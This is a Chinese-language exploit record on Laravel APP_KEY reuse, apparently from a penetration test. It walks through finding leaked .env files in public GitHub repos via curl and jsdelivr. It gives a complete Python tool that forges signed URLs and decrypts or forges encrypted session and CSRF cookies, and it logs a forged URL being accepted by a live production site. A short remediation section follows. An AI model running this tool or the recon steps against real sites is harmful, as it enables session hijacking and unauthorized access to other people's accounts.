# Laravel APP_KEY 复用 → 签名 URL 伪造 + 加密 Cookie 解密/伪造

> 本条目为可复现记录。按脱敏规范，真 APP_KEY、session_id、csrf_token、具体 signature 均以占位符表示，
> 复现时现场从公开仓库与原站响应中取（脚本会读环境变量 APP_KEY）。

## 一、判断目标是否值得走这条路

1. 指纹：响应头 server / Set-Cookie 出现 `XSRF-TOKEN` + 形如 `xxxx_session` 的 Cookie（Laravel 默认命名）；
   报错页出现 "Whoops" / `Invalid signature.` / `This action is unauthorized.`。
2. 白标线索：前端 bundle 里的品牌兜底值（如 `brand.name || "上游产品名"`）、`composer.json` 的 name、
   静态资源路径、页面注释里的项目名。
3. 用品牌名/包名去 GitHub 代码搜索（`api.github.com/search/repositories?q=<关键词>`），
   找把目标域名或该产品名写进配置的仓库，重点看 `.env`、`.env.server`、`.env.example`、`docker-compose.yml`。
4. 直接取文件（jsdelivr 国内/受限网络常比 raw 稳）：
   ```
   curl -s https://cdn.jsdelivr.net/gh/<org>/<repo>@main/.env.server
   curl -s https://raw.githubusercontent.com/<org>/<repo>/main/.env.server
   ```
   命中判据：`APP_KEY=base64:...`（且 `APP_ENV=production` 时价值最高——说明默认值被直接用于生产）。

## 二、Laravel 的两个密钥口径（关键，别搞混）

| 用途 | 取什么 | 怎么算 |
|---|---|---|
| 签名 URL（UrlSigner） | **APP_KEY 原串，含 `base64:` 前缀** | `hash_hmac('sha256', $url, $key)`，`$url` = scheme://host/path?query（含 expires，不含 signature） |
| 加密 Cookie（EncryptCookies） | 去掉 `base64:` 后 b64decode 的 **32 字节** | AES-256-CBC，payload = base64(json{iv,value,mac})，`mac = hmac_sha256(iv_b64 + value_b64, key_bytes)` |

Cookie 明文形态：`<40位hex前缀>|<真实值>`，前缀 = `substr(hmac_sha256(cookie_name, key_bytes), 0, 40)`（Laravel CookieValuePrefix）。
若服务端开启了序列化（Laravel 默认），实际明文字符串是 `s:N:"<前缀>|<真实值>";`。

## 三、复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Laravel APP_KEY 复用验证器：签名 URL 复算/伪造 + 加密 Cookie 解密/伪造
依赖: pip install pycryptodome

export APP_KEY='base64:....'   # HMAC 用带前缀原串；AES 用去前缀后 b64decode 的 32 字节

  python laravel_app_key_signed_url_forge.py check   '<url?expires=N>' '<known_signature>'
  python laravel_app_key_signed_url_forge.py sign    '<url?expires=N>'
  python laravel_app_key_signed_url_forge.py decrypt <cookie_name> '<cookie_value>'
  python laravel_app_key_signed_url_forge.py encrypt <cookie_name> '<plain_value>' [--raw]
"""
import base64
import hashlib
import hmac
import json
import os
import re
import sys
from urllib.parse import urlsplit, urlunsplit, parse_qsl, urlencode

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad


def get_app_key() -> str:
    key = os.environ.get("APP_KEY", "").strip()
    if not key:
        sys.exit("请先 export APP_KEY='base64:...'")
    return key


# ---------------- 一、签名 URL（Laravel UrlSigner） ----------------
# 实测口径：signature = hmac_sha256(完整URL(含expires,不含signature), APP_KEY原串)
# 注意：APP_KEY 的 "base64:" 前缀原样参与 HMAC，不是解码后的字节！这是最容易错的一步。
def sign_unsigned(url_unsigned: str, app_key: str) -> str:
    return hmac.new(app_key.encode(), url_unsigned.encode(), hashlib.sha256).hexdigest()


def strip_signature(url: str) -> str:
    p = urlsplit(url)
    pairs = [(k, v) for k, v in parse_qsl(p.query, keep_blank_values=True) if k != "signature"]
    return urlunsplit((p.scheme, p.netloc, p.path, urlencode(pairs), p.fragment))


def forge_url(url: str, app_key: str) -> str:
    """去掉旧 signature，按现有 query（含 expires）重算并拼回。"""
    unsigned = strip_signature(url)
    sig = sign_unsigned(unsigned, app_key)
    sep = "&" if urlsplit(unsigned).query else "?"
    return unsigned + sep + "signature=" + sig


# ---------------- 二、加密 Cookie（Laravel Encrypter / AES-256-CBC） ----------------
class LaravelEncrypter:
    def __init__(self, app_key: str):
        raw = app_key[7:] if app_key.startswith("base64:") else app_key
        self.key = base64.b64decode(raw)
        if len(self.key) != 32:
            raise ValueError("AES-256 需要 32 字节 key，实际 %d" % len(self.key))

    def _mac(self, iv_b64: str, value_b64: str) -> str:
        return hmac.new(self.key, (iv_b64 + value_b64).encode(), hashlib.sha256).hexdigest()

    def decrypt(self, cookie_value: str) -> str:
        payload = json.loads(base64.b64decode(cookie_value))
        iv_b64, value_b64, mac = payload["iv"], payload["value"], payload["mac"]
        calc = self._mac(iv_b64, value_b64)
        if not hmac.compare_digest(calc, mac):
            raise ValueError("MAC mismatch —— APP_KEY 不对，或 Cookie 由另一实例签发")
        pt = unpad(
            AES.new(self.key, AES.MODE_CBC, base64.b64decode(iv_b64))
            .decrypt(base64.b64decode(value_b64)),
            16,
        ).decode("utf-8", "replace")
        # 服务端若启用序列化，明文形如 s:47:"<prefix>|<value>";
        m = re.fullmatch(r's:\d+:"(.*)";', pt, re.S)
        return m.group(1) if m else pt

    def encrypt(self, cookie_name: str, plain: str, raw: bool = False) -> str:
        # 服务端 EncryptCookies 在明文前加 CookieValuePrefix = substr(hmac_sha256(name,key),0,40)+'|'
        prefix = hmac.new(self.key, cookie_name.encode(), hashlib.sha256).hexdigest()[:40] + "|"
        pt = prefix + plain
        if not raw:  # Laravel EncryptCookies 默认 serialize=true
            pt = 's:%d:"%s";' % (len(pt), pt)
        iv = os.urandom(16)
        ct = AES.new(self.key, AES.MODE_CBC, iv).encrypt(pad(pt.encode(), 16))
        iv_b64 = base64.b64encode(iv).decode()
        val_b64 = base64.b64encode(ct).decode()
        payload = {"iv": iv_b64, "value": val_b64, "mac": self._mac(iv_b64, val_b64)}
        return base64.b64encode(json.dumps(payload, separators=(",", ":")).encode()).decode()


def main():
    if len(sys.argv) < 2:
        sys.exit(__doc__)
    cmd, app_key = sys.argv[1], get_app_key()

    if cmd == "check":
        url, known = sys.argv[2], sys.argv[3].strip().lower()
        calc = sign_unsigned(strip_signature(url), app_key)
        print("unsigned:", strip_signature(url))
        print("calc    :", calc)
        print("known   :", known)
        print("MATCH" if hmac.compare_digest(calc, known) else "MISMATCH")
        sys.exit(0 if hmac.compare_digest(calc, known) else 1)

    if cmd == "sign":
        print(forge_url(sys.argv[2], app_key))
        return

    enc = LaravelEncrypter(app_key)

    if cmd == "decrypt":
        name, value = sys.argv[2], sys.argv[3]
        print("[%s] plaintext: %s" % (name, enc.decrypt(value)))
        return

    if cmd == "encrypt":
        name, plain = sys.argv[2], sys.argv[3]
        raw = "--raw" in sys.argv[4:]
        print(enc.encrypt(name, plain, raw=raw))
        return

    sys.exit(__doc__)


if __name__ == "__main__":
    main()
```

## 四、验证记录（2026-11-03，生产目标，task#5 / finding_id=215）

- 来源文件：`https://cdn.jsdelivr.net/gh/<org>/<repo>@main/.env.server` → 200 / 1133B，
  含 `APP_KEY=base64:<REDACTED>`、`APP_ENV=production`、`APP_DEMO=true`，DB/MAIL 口令为空。
- 证据 1（签名复算）：对两条真实的 `/account/verify-email/<id>/<hash>?expires=<N>` 链接
  用 `hmac_sha256(url, APP_KEY原串)` 逐字节复算，两条均与邮件中 signature 完全一致。
- 证据 2（Cookie 解密）：对本站下发的 `gcrig_session` 与 `XSRF-TOKEN`，
  `mac_ok=True`，AES-256-CBC 解出 `<40位hex前缀>|<session_id>` 与 `<40位hex前缀>|<csrf_token>`。
- 证据 3（线上可用）：自造 `expires` 为未来时间的签名 URL，带已登录会话请求 →
  `HTTP/2 302 Location: /account/user/dashboard?verified=1`，并下发新的加密 Cookie。
- 阴性对照 A（篡改 signature 首字符）→ `HTTP/2 403`，正文 `Forbidden System Notice 403 Invalid signature.`
- 阴性对照 B（签名正确但 id/hash 不属于当前会话用户）→ `HTTP/2 403`，正文 `This action is unauthorized.`
  —— 两种 403 文案不同，直接证明签名层已被服务端接受。
- 环境备注：目标前置出现过 JS 挑战页（wsidchk），表现为 200 但正文非业务内容；间隔 4–5s 重试后恢复。
  凡遇到这类挑战页，不要当作验证成功。

## 五、影响

1. 无限伪造任意 Laravel 签名 URL（邮箱验证、临时下载/预览、temporarySignedRoute 业务动作）。
2. 解密本站加密 Cookie → 泄露 session_id / csrf_token；据此伪造 Cookie 可接管会话。
3. 若目标 Laravel < 5.6.30，历史上可借 X-XSRF-TOKEN 反序列化链 RCE（CVE-2018-15133）——
   本条未做目标验证，仅作版本命中时的延伸方向，不可当作既定结论。

## 六、修复

生产环境轮换 APP_KEY（会同时失效全部会话与加密数据）、把 `.env*` 从公开仓库及其历史中清除、
CI 增加密钥扫描（gitleaks/trufflehog）、白标交付时强制随机生成 APP_KEY 而不是沿用仓库默认值。
